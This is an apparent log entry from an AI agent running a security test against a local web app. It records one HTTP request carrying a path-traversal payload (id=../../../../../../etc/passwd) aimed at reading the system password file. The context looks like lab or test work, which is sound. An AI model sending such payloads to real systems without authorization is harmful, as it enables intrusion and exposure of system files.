# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 补测基础路径遍历载荷完成6项覆盖

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"root:","method":"GET","query-params":"id=../../../../../../etc/passwd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"human_readable_thought":"补测基础路径遍历载荷完成6项覆盖","identifier":"post_php_basic_traversal_test","next_movements":[{"id":"post_php_remaining_bypass","op":"done"}]}
```

